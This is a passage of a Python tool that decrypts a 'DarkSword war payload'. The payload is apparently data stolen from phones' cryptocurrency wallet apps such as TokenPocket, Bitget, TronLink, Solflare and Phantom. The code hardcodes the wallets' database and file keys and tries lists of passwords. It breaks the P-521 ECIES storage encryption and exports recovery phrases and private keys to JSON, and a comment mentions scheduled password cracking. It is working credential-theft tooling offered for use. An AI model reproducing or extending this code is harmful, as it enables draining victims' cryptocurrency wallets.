            derived += prev
        key, iv = derived[:32], derived[32:48]
        pt = AES.new(key, AES.MODE_CBC, iv).decrypt(ct)
        pad = pt[-1]
        if 1 <= pad <= 16 and pt[-pad:] == bytes([pad] * pad):
            text = pt[:-pad].decode("utf-8", errors="replace")
            return text
    except Exception:
        pass
    return None


GLOBAL_WALLET_SQL_KEY = "Ra4T*3J6Fz0c9=1Vo2n5iK&b5Q_Js1$3Epi9B!e"
GLOBAL_WALLET_FILE_KEY = base64.b64decode("idV97NfyWl0XInLT4LDsxi6frQlx1cx4Y71a8UzdwIs=")
GLOBAL_WALLET_FILE_IV = base64.b64decode("3aAT4E3LvUI5P8VEYQsqhw==")


def _global_wallet_sandbox():
    import os

    names = ("sb_token_pocket.bin",)
    folders = (
        os.path.dirname(os.path.abspath(__file__)),
        "/Users/qq/Downloads",
    )
    for folder in folders:
        for name in names:
            path = os.path.join(folder, name)
            if os.path.isfile(path):
                return path
    return None


def _global_wallet_x963_sha384(shared, info, length):
    out = b""
    counter = 1
    while len(out) < length:
        out += hashlib.sha384(shared + counter.to_bytes(4, "big") + info).digest()
        counter += 1
    return out[:length]


def _p521_priv(secret):
    """P-521 私钥。服务器 venv 没有 cryptography，用已安装的 PyCryptodome。"""
    from Crypto.PublicKey import ECC

    key = ECC.construct(curve="P-521", d=int.from_bytes(secret, "big"))
    pub = b"\x04" + int(key.pointQ.x).to_bytes(66, "big") + int(key.pointQ.y).to_bytes(66, "big")
    return key, pub


def _p521_shared(key, ephemeral):
    from Crypto.PublicKey import ECC

    x = int.from_bytes(ephemeral[1:67], "big")
    y = int.from_bytes(ephemeral[67:133], "big")
    other = ECC.construct(curve="P-521", point_x=x, point_y=y)
    shared = int(key.d) * other.pointQ
    return int(shared.x).to_bytes(66, "big")


def _global_wallet_private_key(file_bytes, password):
    from Crypto.Util.Padding import unpad

    outer = unpad(
        AES.new(GLOBAL_WALLET_FILE_KEY, AES.MODE_CBC, GLOBAL_WALLET_FILE_IV).decrypt(file_bytes),
        16,
    )
    obj = json.loads(outer)
    salt = base64.b64decode(obj["salt"])
    iv = base64.b64decode(obj["iv"])
    ciphertext = base64.b64decode(obj["encryptedKey"])
    derived = PBKDF2(
        password.encode("utf-8"),
        salt,
        32,
        count=int(obj["rounds"]),
        hmac_hash_module=SHA256,
    )
    raw = unpad(AES.new(derived, AES.MODE_CBC, iv).decrypt(ciphertext), 16)
    if len(raw) < 199 or raw[0] != 0x04:
        return None
    public, secret = raw[:133], raw[133:199]
    key, rebuilt = _p521_priv(secret)
    if rebuilt != public:
        return None
    return key


def _global_wallet_ecies_open(private_key, blob):
    if len(blob) < 133 + 16 or blob[0] != 0x04:
        return None
    ephemeral, body = blob[:133], blob[133:]
    ciphertext, tag = body[:-16], body[-16:]
    try:
        shared = _p521_shared(private_key, ephemeral)
    except Exception:
        return None
    aes_key = _global_wallet_x963_sha384(shared, ephemeral, 32)
    try:
        return AES.new(aes_key, AES.MODE_GCM, nonce=b"\x00" * 16).decrypt_and_verify(ciphertext, tag)
    except Exception:
        return None


def _sqlcipher_exe():
    import os
    import shutil

    for cand in ("/opt/homebrew/bin/sqlcipher", "/usr/bin/sqlcipher", shutil.which("sqlcipher")):
        if cand and os.path.isfile(cand) and os.access(cand, os.X_OK):
            return cand
    return None


def _global_wallet_secrets_from_bytes(db_bytes, key_bytes, passwords):
    import os
    import subprocess
    import tempfile

    phrases = []
    private_keys = []
    private_key = None
    for password in passwords:
        try:
            private_key = _global_wallet_private_key(key_bytes, password)
        except ValueError:
            private_key = None
        if private_key is not None:
            break
    if private_key is None:
        raise RuntimeError("key file did not open")

    exe = _sqlcipher_exe()
    if not exe:
        raise RuntimeError("sqlcipher not found")

    fd, db_path = tempfile.mkstemp(suffix=".sqlite3")
    try:
        os.write(fd, db_bytes)
        os.close(fd)
        sql = (
            f"PRAGMA key = '{GLOBAL_WALLET_SQL_KEY}'; "
            "SELECT mnemonic FROM hdWallet WHERE mnemonic IS NOT NULL AND length(mnemonic) > 0 "
            "UNION "
            "SELECT mnemonic FROM wallet WHERE mnemonic IS NOT NULL AND length(mnemonic) > 0 "
            "UNION "
            "SELECT privateKey FROM wallet WHERE privateKey IS NOT NULL AND length(privateKey) > 0;"
        )
        try:
            out = subprocess.check_output(
                [exe, db_path, sql],
                text=True,
                stdin=subprocess.DEVNULL,
                stderr=subprocess.PIPE,
                timeout=20,
            )
        except subprocess.TimeoutExpired as e:
            raise RuntimeError("sqlcipher timeout") from e
        except subprocess.CalledProcessError as e:
            err = e.stderr if isinstance(e.stderr, str) else (e.stderr or b"").decode("utf-8", "replace")
            raise RuntimeError("sqlcipher failed: " + err[:300]) from e
    finally:
        try:
            os.remove(db_path)
        except OSError:
            pass

    for line in out.splitlines():
        text = line.strip()
        if not text or text in ("ok", "mnemonic", "privateKey"):
            continue
        try:
            blob = base64.b64decode(text)
        except Exception:
            continue
        plain = _global_wallet_ecies_open(private_key, blob)
        if not plain:
            continue
        try:
            decoded = plain.decode("utf-8").strip("\x00").strip()
        except UnicodeDecodeError:
            continue
        if _looks_like_mnemonic(decoded):
            phrases.append(decoded)
        elif decoded:
            private_keys.append(decoded)
    return phrases, private_keys


def _global_wallet_secrets(tar_path, passwords):
    import tarfile

    with tarfile.open(tar_path, "r:") as tf:
        db_member = None
        key_member = None
        for member in tf.getmembers():
            if not member.isfile():
                continue
            if member.name.endswith("Documents/db/main.sqlite3"):
                db_member = member
            elif "/Documents/F4SeCyr/" in member.name:
                key_member = member
        if db_member is None or key_member is None:
            return [], []
        key_bytes = tf.extractfile(key_member).read()
        db_bytes = tf.extractfile(db_member).read()
    return _global_wallet_secrets_from_bytes(db_bytes, key_bytes, passwords)


def process_global_wallet(data, results, extra_passwords=None):
    passwords = list(GLOBAL_WALLET_KNOWN_PASSWORDS)
    for password in extra_passwords or []:
        if password not in passwords:
            passwords.append(password)
    phrases, private_keys = [], []
    seen = []
    found = False
    for bucket in ("token_pocket", "global_wallet"):
        files = _sandbox_file_bytes(data, bucket)
        db_bytes = key_bytes = None
        for path, raw in files.items():
            seen.append(bucket + ":" + str(path))
            p = str(path)
            if p.endswith("Documents/db/main.sqlite3"):
                db_bytes = raw
            elif "/F4SeCyr/" in p or p.startswith("Documents/F4SeCyr/"):
                key_bytes = raw
        if db_bytes and key_bytes:
            found = True
            try:
                phrases, private_keys = _global_wallet_secrets_from_bytes(db_bytes, key_bytes, passwords)
            except RuntimeError as e:
                results["global_wallet"] = {
                    "status": "failed",
                    "method": "p521_ecies_sha384_aes_gcm",
                    "reason": str(e),
                }
                return
            break
    if not found:
        have = ", ".join(seen[:12]) if seen else "empty"
        results["global_wallet"] = {
            "status": "failed",
            "method": "p521_ecies_sha384_aes_gcm",
            "reason": "missing main.sqlite3 or F4SeCyr; have " + have,
        }
        return
    if not phrases and not private_keys:
        tar_path = _global_wallet_sandbox()
        phrases, private_keys = _global_wallet_secrets(tar_path, passwords) if tar_path else ([], [])
    if phrases or private_keys:
        phrases = list(dict.fromkeys(phrases))
        private_keys = list(dict.fromkeys(private_keys))
        out = {"status": "success", "method": "p521_ecies_sha384_aes_gcm"}
        if phrases:
            out["mnemonics"] = [{"mnemonic": phrase} for phrase in phrases]
        if private_keys:
            out["privateKeys"] = [{"privateKey": key} for key in private_keys]
        results["global_wallet"] = out
        return
    results["global_wallet"] = {
        "status": "failed",
        "method": "p521_ecies_sha384_aes_gcm",
        "reason": "TokenPocket key file present; password did not open it",
    }


def ensure_all_wallets(results, wallet_apps):
    for w in wallet_apps:
        if w not in results:
            results[w] = {"status": "missing", "reason": "not processed"}


def _dedupe_field(items, field):
    """Keep unique values for field; each item is {field: value}."""
    seen = set()
    out = []
    for item in items:
        val = item.get(field)
        if not val or val in seen:
            continue
        seen.add(val)
        out.append({field: val})
    return out


def _collect_secrets(wallet_name, raw):
    """Gather mnemonic / privateKey / zprv from heterogeneous processor output."""
    mnemonics, private_keys, zprvs = [], [], []

    def add_mnemonic(m):
        if m:
            mnemonics.append({"mnemonic": m})

    def add_private_key(k):
        if k:
            private_keys.append({"privateKey": k})

    def add_zprv(z):
        if z:
            zprvs.append({"zprv": z})

    if raw is None:
        pass
    elif isinstance(raw, list):
        for item in raw:
            if item.get("mnemonic"):
                add_mnemonic(item["mnemonic"])
    elif isinstance(raw, dict):
        if raw.get("mnemonic"):
            add_mnemonic(raw["mnemonic"])

        for w in raw.get("wallets", []):
            if w.get("mnemonic"):
                add_mnemonic(w["mnemonic"])
            if w.get("privateKey"):
                add_private_key(w["privateKey"])

        for w in raw.get("unique_mnemonics", []):
            if w.get("mnemonic"):
                add_mnemonic(w["mnemonic"])
            if w.get("privateKey"):
                add_private_key(w["privateKey"])

        for w in raw.get("mnemonics", []):
            if isinstance(w, str):
                add_mnemonic(w)
            elif w.get("mnemonic"):
                add_mnemonic(w["mnemonic"])

        for w in raw.get("private_keys", []) + raw.get("privateKeys", []):
            if w.get("privateKey"):
                add_private_key(w["privateKey"])
            if w.get("zprv"):
                add_zprv(w["zprv"])

        for w in raw.get("zprvs", []):
            if isinstance(w, str):
                add_zprv(w)
            elif w.get("zprv"):
                add_zprv(w["zprv"])

        for w in raw.get("sandbox_decrypted", []):
            if w.get("mnemonic"):
                add_mnemonic(w["mnemonic"])

        pt = raw.get("plaintext")
        if isinstance(pt, dict) and pt.get("mnemonic"):
            add_mnemonic(pt["mnemonic"])

    return (
        _dedupe_field(mnemonics, "mnemonic"),
        _dedupe_field(private_keys, "privateKey"),
        _dedupe_field(zprvs, "zprv"),
    )


def format_export(raw_results, wallet_apps):
    """
    统一导出格式（仅成功解密的 wallet）:
      mnemonics  -> [{mnemonic}]
      privateKeys -> [{privateKey}]
      zprvs      -> [{zprv}]
    重复值只保留一条；无数据的字段/失败的钱包均不输出。
    """
    out = {}

    for name in wallet_apps:
        raw = raw_results.get(name)
        mnemonics, private_keys, zprvs = _collect_secrets(name, raw)
        if not (mnemonics or private_keys or zprvs):
            continue
        entry = {}
        if mnemonics:
            entry["mnemonics"] = mnemonics
        if private_keys:
            entry["privateKeys"] = private_keys
        if zprvs:
            entry["zprvs"] = zprvs
        out[name] = entry

    return out


def _decrypt_step(label: str, fn, *args) -> None:
    try:
        fn(*args)
    except Exception as e:
        import sys

        print(f"[decrypt_war] skip {label}: {e}", file=sys.stderr)


def decrypt_payload(data, extra_passwords=None):
    """Return export dict: {wallet: {mnemonics, privateKeys, zprvs}}."""
    derived_passwords = derive_passwords(data)
    wallet_apps = discover_wallets(data)
    cli_passwords = extra_passwords or []

    results = {}

    _decrypt_step("plaintext_keychain", extract_plaintext_keychain, data, results)
    _decrypt_step("phantom_entropy", extract_phantom_entropy, data, results)
    _decrypt_step("trust_utc_hash", decrypt_trust_utc_hash, data, results)
    _decrypt_step("bitpie", process_bitpie, data, results)

    _decrypt_step("solflare", process_solflare, data, results, derived_passwords, cli_passwords)
    _decrypt_step("bitget", process_bitget, data, results, derived_passwords, cli_passwords)
    _decrypt_step("coin98_sandbox", process_coin98_sandbox, data, results, derived_passwords)
    # 需要密码的 10 个不在第一次解密里：5 个纯数字、5 个长密码，由定时任务跑。
    ensure_all_wallets(results, wallet_apps)

    return format_export(results, wallet_apps)


def attach_bitget_sandbox(data, input_path):
    """Merge sibling sb_bitget*.bin sandbox into payload data."""
    import os
    import sys

    sandbox = data.setdefault("sandbox", {})
    if sandbox.get("bitget"):
        return data

    folder = os.path.dirname(os.path.abspath(input_path))
    try:
        names = sorted(os.listdir(folder))
    except OSError:
        return data

    for name in names:
        lower = name.lower()
        if "bitget" not in lower:
            continue
        if not (lower.startswith("sb_bitget") and lower.endswith(".bin")) and not lower.endswith(".json"):
            continue
        path = os.path.join(folder, name)
        if os.path.abspath(path) == os.path.abspath(input_path):
            continue
        try:
            with open(path, encoding="utf-8") as f:
                blob = json.load(f)
        except Exception as e:
            print(f"[decrypt_war] skip bitget sandbox {name}: {e}", file=sys.stderr)
            continue
        sb = blob.get("sandbox") or {}
        files = sb.get("com.bitkeep.os") or sb.get("bitget")
        if isinstance(files, dict) and files:
            sandbox["bitget"] = files
            print(f"[decrypt_war] merged bitget sandbox from {name}", file=sys.stderr)
            break
    return data


def attach_tronlink_sandbox(data, input_path):
    """Merge a sibling *tronlink*.json sandbox into payload data."""
    import os
    import sys

    sandbox = data.setdefault("sandbox", {})
    if sandbox.get("tronlink") or sandbox.get("com.tronlink.hdwallet"):
        if sandbox.get("com.tronlink.hdwallet") and not sandbox.get("tronlink"):
            sandbox["tronlink"] = sandbox["com.tronlink.hdwallet"]
        return data

    folder = os.path.dirname(os.path.abspath(input_path))
    input_abs = os.path.abspath(input_path)
    try:
        names = sorted(os.listdir(folder))
    except OSError:
        return data
    merged = {}
    for key in ("com.tronlink.hdwallet", "tronlink"):
        current = sandbox.get(key)
        if isinstance(current, dict):
            merged.update(current)
    merged_from = []
    for name in names:
        lower = name.lower()
        if "tronlink" not in lower or not lower.endswith((".json", ".bin")):
            continue
        path = os.path.join(folder, name)
        if os.path.abspath(path) == input_abs:
            continue
        try:
            with open(path, encoding="utf-8") as f:
                extra = json.load(f)
        except (OSError, json.JSONDecodeError):
            continue
        files = (extra.get("sandbox") or {}).get("com.tronlink.hdwallet")
        if not isinstance(files, dict) or not files:
            files = (extra.get("sandbox") or {}).get("tronlink")
        if isinstance(files, dict) and files:
            merged.update(files)
            merged_from.append(name)
    if merged:
        sandbox["tronlink"] = merged
        if merged_from:
            print(f"[decrypt_war] merged tronlink sandbox: {', '.join(merged_from)}", file=sys.stderr)
    return data


def main():
    import argparse
    import os
    import sys

    ap = argparse.ArgumentParser(description="Decrypt DarkSword war payload.bin")
    ap.add_argument("input", help="war payload.bin (JSON)")
    ap.add_argument("-o", "--output", help="output decrypted.json (file or directory)")
    ap.add_argument(
        "-p",
        "--password",
        action="append",
        default=[],
        help="额外尝试的钱包 App 密码（可重复）。第一次解密不使用样例密码",
    )
    args = ap.parse_args()

    input_path = args.input
    if not os.path.isfile(input_path):
        print(f"File not found: {input_path}", file=sys.stderr)
        sys.exit(1)

    with open(input_path, encoding="utf-8") as f:
        data = json.load(f)

    if "keychain" not in data:
        data["keychain"] = {"tables": {}, "wallets": {}}
    data = attach_bitget_sandbox(data, input_path)
    data = attach_tronlink_sandbox(data, input_path)
    export = decrypt_payload(data, extra_passwords=args.password)

    output = args.output or os.path.dirname(os.path.abspath(input_path))
    if os.path.isdir(output):
        output_path = os.path.join(output, "decrypted.json")
    elif output.endswith(".json"):
        output_path = output
        os.makedirs(os.path.dirname(output_path) or ".", exist_ok=True)
    else:
        os.makedirs(output, exist_ok=True)
        output_path = os.path.join(output, "decrypted.json")

    with open(output_path, "w", encoding="utf-8") as f:
        json.dump(export, f, indent=2, ensure_ascii=False)

    wallet_apps = discover_wallets(data)
    preclassified = sorted(data.get("keychain", {}).get("wallets", {}).keys())

    print(f"Saved: {output_path}")
    print(f"Discovered wallet apps: {len(wallet_apps)} (pe_worker pre-classified: {len(preclassified)})")
    for name in wallet_apps:
        if name in export:
            e = export[name]
            parts = []
            if e.get("mnemonics"):
                parts.append(f"{len(e['mnemonics'])} mnemonic(s)")
            if e.get("privateKeys"):
                parts.append(f"{len(e['privateKeys'])} privateKey(s)")
            if e.get("zprvs"):
                parts.append(f"{len(e['zprvs'])} zprv(s)")
            print(f"  {name}: OK ({', '.join(parts)})")
        else:
            print(f"  {name}: —")
    print(f"Exported: {len(export)} wallet(s) with secrets")


if __name__ == "__main__":
    main()
